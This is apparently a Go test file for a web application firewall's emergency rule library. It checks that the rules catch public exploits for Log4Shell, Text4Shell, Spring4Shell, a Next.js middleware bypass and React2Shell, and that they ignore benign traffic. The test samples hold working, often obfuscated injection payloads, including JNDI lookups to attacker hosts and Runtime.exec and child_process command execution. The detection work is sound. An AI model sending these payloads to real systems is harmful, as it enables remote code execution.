package edgewaf

import (
	"encoding/json"
	"net/url"
	"os"
	"slices"
	"strings"
	"testing"

	"github.com/onebox-faas/faas/pkg/api"
	"github.com/onebox-faas/faas/pkg/gateway"
)

// emergencyLibraryPath is the starter set of WAF emergency rules operators
// add by id (deploy/waf-emergency/README.md), embedded as EmergencyLibrary.
const emergencyLibraryPath = "emergency_library.json"

func loadEmergencyLibrary(t testing.TB) api.EdgeWAFEmergencyRuleSet {
	t.Helper()
	set, err := EmergencyLibrary()
	if err != nil {
		t.Fatalf("embedded library: %v", err)
	}
	return set
}

func loadEmergencyLibraryFrom(t testing.TB, path string) api.EdgeWAFEmergencyRuleSet {
	t.Helper()
	raw, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	dec := json.NewDecoder(strings.NewReader(string(raw)))
	dec.DisallowUnknownFields()
	var set api.EdgeWAFEmergencyRuleSet
	if err := dec.Decode(&set); err != nil {
		t.Fatalf("library: %v", err)
	}
	return set
}

func multipartSample(header map[string]string, uri, boundary string, parts [][2]string) gateway.WAFSample {
	var b strings.Builder
	for _, p := range parts {
		b.WriteString("--" + boundary + "\r\nContent-Disposition: form-data; name=\"" + p[0] + "\"\r\n\r\n" + p[1] + "\r\n")
	}
	b.WriteString("--" + boundary + "--\r\n")
	s := emergencySample(header, uri, b.String())
	s.Header.Set("Content-Type", "multipart/form-data; boundary="+boundary)
	return s
}

// multipartFileSample uploads one file named filename.
func multipartFileSample(uri, filename string) gateway.WAFSample {
	const boundary = "----gregaleUpload"
	body := "--" + boundary + "\r\nContent-Disposition: form-data; name=\"file\"; filename=\"" + filename + "\"\r\n" +
		"Content-Type: image/png\r\n\r\nPNG\r\n--" + boundary + "--\r\n"
	s := emergencySample(nil, uri, body)
	s.Header.Set("Content-Type", "multipart/form-data; boundary="+boundary)
	return s
}

func jsonSample(uri, body string) gateway.WAFSample {
	s := emergencySample(nil, uri, body)
	s.Header.Set("Content-Type", "application/json")
	return s
}

// xmlSample is a POST with an XML body, which Coraza parses into XML:/* and
// XML://@*.
func xmlSample(uri, body string) gateway.WAFSample {
	s := emergencySample(nil, uri, body)
	s.Header.Set("Content-Type", "application/xml")
	return s
}

// typedSample is a POST whose body is sent with Content-Type ct ("" sends
// none).
func typedSample(uri, ct, body string) gateway.WAFSample {
	s := emergencySample(nil, uri, body)
	s.Header.Del("Content-Type")
	if ct != "" {
		s.Header.Set("Content-Type", ct)
	}
	return s
}

// adr: 20261202210153 — every rule in the starter library compiles, is in
// observe (an operator blocks only after watching matches), matches the
// public exploit for its CVE and leaves ordinary traffic alone.
func TestEmergencyLibrary(t *testing.T) {
	set := loadEmergencyLibrary(t)
	if p := set.Validate(); p != nil {
		t.Fatalf("library: %s", p.Detail)
	}
	for _, r := range set.Rules {
		if r.Mode != api.EdgeWAFEmergencyModeObserve {
			t.Errorf("%s: mode %s, want observe", r.ID, r.Mode)
		}
		if !strings.HasPrefix(r.Reference, "CVE-") {
			t.Errorf("%s: reference %q is not a CVE", r.ID, r.Reference)
		}
	}
	e, err := CompileEmergency(set)
	if err != nil {
		t.Fatal(err)
	}
	attacks := emergencyLibraryAttacks()
	for name, tc := range attacks {
		got, err := e.Check(tc.s, nil)
		if err != nil {
			t.Fatalf("%s: %v", name, err)
		}
		var ids []string
		for _, m := range got {
			ids = append(ids, m.Rule.ID)
		}
		if !slices.Contains(ids, tc.want) {
			t.Errorf("%s: matched %v, want %s", name, ids, tc.want)
		}
	}

	benign := emergencyLibraryBenign()
	for name, s := range benign {
		got, err := e.Check(s, nil)
		if err != nil {
			t.Fatalf("%s: %v", name, err)
		}
		if len(got) > 0 {
			t.Errorf("%s: benign request matched %s", name, got[0].Rule.ID)
		}
	}
}

type emergencyAttack struct {
	s    gateway.WAFSample
	want string
}

// emergencyLibraryAttacks are public exploits for the library's CVEs, by the
// rule each must match.
func emergencyLibraryAttacks() map[string]emergencyAttack {
	q := url.QueryEscape
	rscBody := `{"then":"$1:__proto__:then","status":"resolved_model","reason":-1,"value":"{\"then\":\"$B1337\"}",` +
		`"_response":{"_prefix":"process.mainModule.require('child_process').execSync('id');","_formData":{"get":"$1:constructor:constructor"}}}`
	return map[string]emergencyAttack{
		"log4shell user agent":    {emergencySample(map[string]string{"User-Agent": "${jndi:ldap://203.0.113.9:1389/a}"}, "/", ""), "GM-0001"},
		"log4shell nested lookup": {emergencySample(nil, "/search?q="+q("${${lower:j}ndi:ldap://x/a}"), ""), "GM-0001"},
		"log4shell json body":     {jsonSample("/api/login", `{"username":"${jndi:rmi://x/a}"}`), "GM-0001"},
		"log4shell cookie":        {emergencySample(map[string]string{"Cookie": "session=${jndi:dns://x}"}, "/", ""), "GM-0001"},
		// Obfuscations Log4j itself unfolds, and escapes the app's own
		// decoder undoes before the string reaches a logger.
		"log4shell default lookups":  {emergencySample(nil, "/?q="+q("${${::-j}${::-n}${::-d}${::-i}:ldap://x/a}"), ""), "GM-0001"},
		"log4shell inner default":    {emergencySample(nil, "/?q="+q("${j${::-n}di:ldap://x/a}"), ""), "GM-0001"},
		"log4shell env default":      {emergencySample(map[string]string{"X-Api-Version": "${${env:NaN:-j}ndi:ldap://x/a}"}, "/", ""), "GM-0001"},
		"log4shell upper lookups":    {emergencySample(nil, "/?q="+q("${${upper:j}${lower:N}di:ldap://x/a}"), ""), "GM-0001"},
		"log4shell json escape":      {jsonSample("/api/login", `{"username":"\u0024\u007bjndi:ldap://x/a}"}`), "GM-0001"},
		"log4shell js escape header": {emergencySample(map[string]string{"User-Agent": `\u0024{jndi:ldap://x/a}`}, "/", ""), "GM-0001"},
		"log4shell any default":      {emergencySample(map[string]string{"X-Api-Version": "${${what:ever:-j}${some:thing:-n}${other:thing:-d}${and:last:-i}:ldap://x/a}"}, "/", ""), "GM-0001"},
		"log4shell empty default":    {emergencySample(nil, "/?q="+q("${${:-j}ndi:ldap://x/a}"), ""), "GM-0001"},
		"text4shell netdoc":          {emergencySample(nil, "/render?tpl="+q("${url:UTF-8:netdoc:/etc/passwd}"), ""), "GM-0003"},
		"react2shell deep path":      {jsonSample("/", `["$1:a:constructor:constructor"]`), "GM-0005"},
		// React sends server-action arguments without files as text/plain.
		"react2shell text/plain":  {typedSample("/", "text/plain;charset=UTF-8", `[{"then":"$1:__proto__:then"},{"get":"$1:constructor:constructor"}]`), "GM-0005"},
		"react2shell deep proto":  {typedSample("/", "text/plain;charset=UTF-8", `["$0:0:a:__proto__:then"]`), "GM-0005"},
		"react2shell js escape":   {jsonSample("/", `["\u00241:__proto__:then"]`), "GM-0005"},
		"log4shell xml element":   {xmlSample("/soap", `<?xml version="1.0"?><req><name>${jndi:ldap://x/a}</name></req>`), "GM-0001"},
		"log4shell xml attribute": {xmlSample("/soap", `<?xml version="1.0"?><req name="${jndi:ldap://x/a}"/>`), "GM-0001"},
		// Malformed XML: Coraza's parser drops every value, so the raw body
		// must still be read.
		"log4shell xml malformed":  {xmlSample("/soap", `<req><name>${jndi:ldap://x/a}</name></req></oops>`), "GM-0001"},
		"log4shell xml bad before": {xmlSample("/soap", `<req></b><name>${jndi:ldap://x/a}</name></req>`), "GM-0001"},
		"text4shell xml malformed": {xmlSample("/render", `<tpl>${script:javascript:1}</tpl></oops>`), "GM-0003"},
		// A body no parser claims is still read raw.
		"log4shell text/plain body": {typedSample("/soap", "text/plain", `<a>${jndi:ldap://x/a}</a>`), "GM-0001"},
		"log4shell untyped body":    {typedSample("/soap", "", `<a>${jndi:ldap://x/a}</a>`), "GM-0001"},
		"text4shell octet body":     {typedSample("/render", "application/octet-stream", `${script:javascript:1}`), "GM-0003"},
		"text4shell cookie":         {emergencySample(map[string]string{"Cookie": "tpl=${script:javascript:1}"}, "/", ""), "GM-0003"},
		"text4shell dollar default": {emergencySample(nil, "/render?tpl="+q("${:-$}{script:javascript:1}"), ""), "GM-0003"},
		"log4shell dollar default":  {emergencySample(map[string]string{"User-Agent": "${:1337:-x$}{jndi:ldap://x/a}"}, "/", ""), "GM-0001"},
		"text4shell xml element":    {xmlSample("/render", `<tpl>${script:javascript:java.lang.Runtime.getRuntime().exec(1)}</tpl>`), "GM-0003"},
		"log4shell html entity":     {emergencySample(nil, "/c", "comment="+q("$&lbrace;jndi:ldap://x/a}")), "GM-0001"},
		"log4shell double encoded":  {emergencySample(nil, "/?q=%2524%257Bjndi:ldap://x/a%257D", ""), "GM-0001"},
		"text4shell url lookup":     {emergencySample(nil, "/render?tpl="+q("${url:UTF-8:https://attacker.example/x}"), ""), "GM-0003"},
		// Lookups in a JSON key or an upload's file name reach a logger as
		// often as values do (ADR-20261202210153 amendment 9).
		"log4shell json key":           {jsonSample("/api/login", `{"${jndi:ldap://x/a}":"1"}`), "GM-0001"},
		"log4shell nested json key":    {jsonSample("/api/login", `{"user":{"${${lower:j}ndi:ldap://x/a}":1}}`), "GM-0001"},
		"log4shell form key":           {emergencySample(nil, "/c", q("${jndi:ldap://x/a}")+"=1"), "GM-0001"},
		"log4shell multipart filename": {multipartFileSample("/upload", "${jndi:ldap://x/a}.png"), "GM-0001"},
		"text4shell json key":          {jsonSample("/render", `{"${script:javascript:1}":"x"}`), "GM-0003"},
		"text4shell json escape":       {jsonSample("/render", `{"tpl":"\u0024\u007bscript:javascript:java.lang.Runtime.getRuntime().exec('id')}"}`), "GM-0003"},
		"spring4shell":                 {emergencySample(nil, "/greeting", "class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di&x=1"), "GM-0002"},
		"spring4shell query":           {emergencySample(nil, "/greeting?class.module.classLoader.URLs%5B0%5D=0", ""), "GM-0002"},
		"text4shell":                   {emergencySample(nil, "/render?tpl="+q("${script:javascript:java.lang.Runtime.getRuntime().exec('id')}"), ""), "GM-0003"},
		"text4shell header":            {emergencySample(map[string]string{"X-Template": "${dns:address|attacker.example}"}, "/", ""), "GM-0003"},
		"next middleware bypass":       {emergencySample(map[string]string{"X-Middleware-Subrequest": "middleware:middleware:middleware:middleware:middleware"}, "/admin", ""), "GM-0004"},
		"react2shell multipart": {multipartSample(map[string]string{"Next-Action": "x"}, "/", "----WebKitFormBoundaryx8jO2oVc6SWP3Sad",
			[][2]string{{"0", rscBody}, {"1", `"$@0"`}}), "GM-0005"},
	}
}

// emergencyLibraryBenign is ordinary traffic no library rule may match.
func emergencyLibraryBenign() map[string]gateway.WAFSample {
	q := url.QueryEscape
	browser := map[string]string{
		"User-Agent": "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/129.0.0.0 Safari/537.36",
		"Accept":     "text/html,application/xhtml+xml",
		"Cookie":     "_ga=GA1.1.1234567890.1697040000; session=eyJ1aWQiOjQyfQ.c2lnbmF0dXJl; theme=dark",
	}
	return map[string]gateway.WAFSample{
		"page":                emergencySample(browser, "/", ""),
		"template braces":     emergencySample(browser, "/docs?q="+q("${name} and ${greeting}"), ""),
		"shell variable text": emergencySample(nil, "/snippets?code="+q("echo ${HOME} ${PATH}"), ""),
		"class parameter":     emergencySample(nil, "/signup", "class=premium&module=billing&name=Ada"),
		"form with dollars":   emergencySample(nil, "/checkout", "note="+q("costs $5: constructor kit")),
		"react action":        multipartSample(map[string]string{"Next-Action": "7f3a"}, "/", "----b", [][2]string{{"1_name", "Ada"}, {"0", `["$K1"]`}}),
		"json money":          jsonSample("/api/orders", `{"items":[{"sku":"A-100","price":"$12:99"}],"note":"$1 off: constructor sets"}`),
		"url in query":        emergencySample(nil, "/go?next="+q("https://example.com/a?b=c#d"), ""),
		"xml order":           xmlSample("/api/orders", `<?xml version="1.0"?><order id="A-100"><note>costs $12 &amp; ships {fast}</note></order>`),
		"maven pom":           xmlSample("/api/build", `<project><version>${revision}</version><url>${project.url}/${env.BRANCH}</url><name>${project.artifactId:-app}</name></project>`),
		"latex braces":        emergencySample(nil, "/paste", "content="+q(`\newcommand{\x}{jndi:ldap} and map{a}{jndi:x}`)),
		// Code and config users paste into chat, paste and config apps
		// nest ${...${...}} without any Log4j lookup (scripts/waf-fp-corpus).
		"shell nested default": jsonSample("/api/chat", `{"content":"PORT=${PORT:-${DEFAULT_PORT}}"}`),
		"shell array index":    emergencySample(nil, "/paste", "content="+q(`echo "${arr[${i}]}"`)),
		"compose image":        emergencySample(nil, "/search?q="+q("image: ${REGISTRY:-${DEFAULT_REGISTRY}}/web:${TAG:-latest}"), ""),
		"shell env default":    jsonSample("/api/chat", `{"content":"APP_ENV=${APP_ENV:-${ENV:-dev}}"}`),
		"makefile nested":      emergencySample(nil, "/paste", "content="+q("OUT=${BUILD_DIR}/${${NAME}_VERSION}")),
		"js nested template":   jsonSample("/api/chat", "{\"content\":\"const l = `${user ? `${user.first}` : 'guest'}`\"}"),
		"spring nested":        emergencySample(nil, "/paste", "content="+q("app.base=${APP_BASE:${server.url}}")),
		"spring url default":   jsonSample("/api/config", `{"line":"spring.datasource.url=${url:jdbc:postgresql://localhost/app}"}`),
		"grafana url variable": emergencySample(nil, "/d?panel="+q("${url:raw}/dashboards"), ""),
		// React escapes a string that starts with $ as $$: never a reference.
		"react escaped string": multipartSample(map[string]string{"Next-Action": "7f3a"}, "/", "----b", [][2]string{{"0", `["$$1:constructor"]`}}),
		// React's own text/plain encoding of a repeated object with a key
		// named constructor (scripts/waf-fp-corpus/react.mjs).
		"react path reference": typedSample("/dashboard", "text/plain;charset=UTF-8", `[{"a":{"constructor":{"name":"Grace"}},"b":"$0:0:a","c":"$0:0:a:constructor"}]`),
	}
}
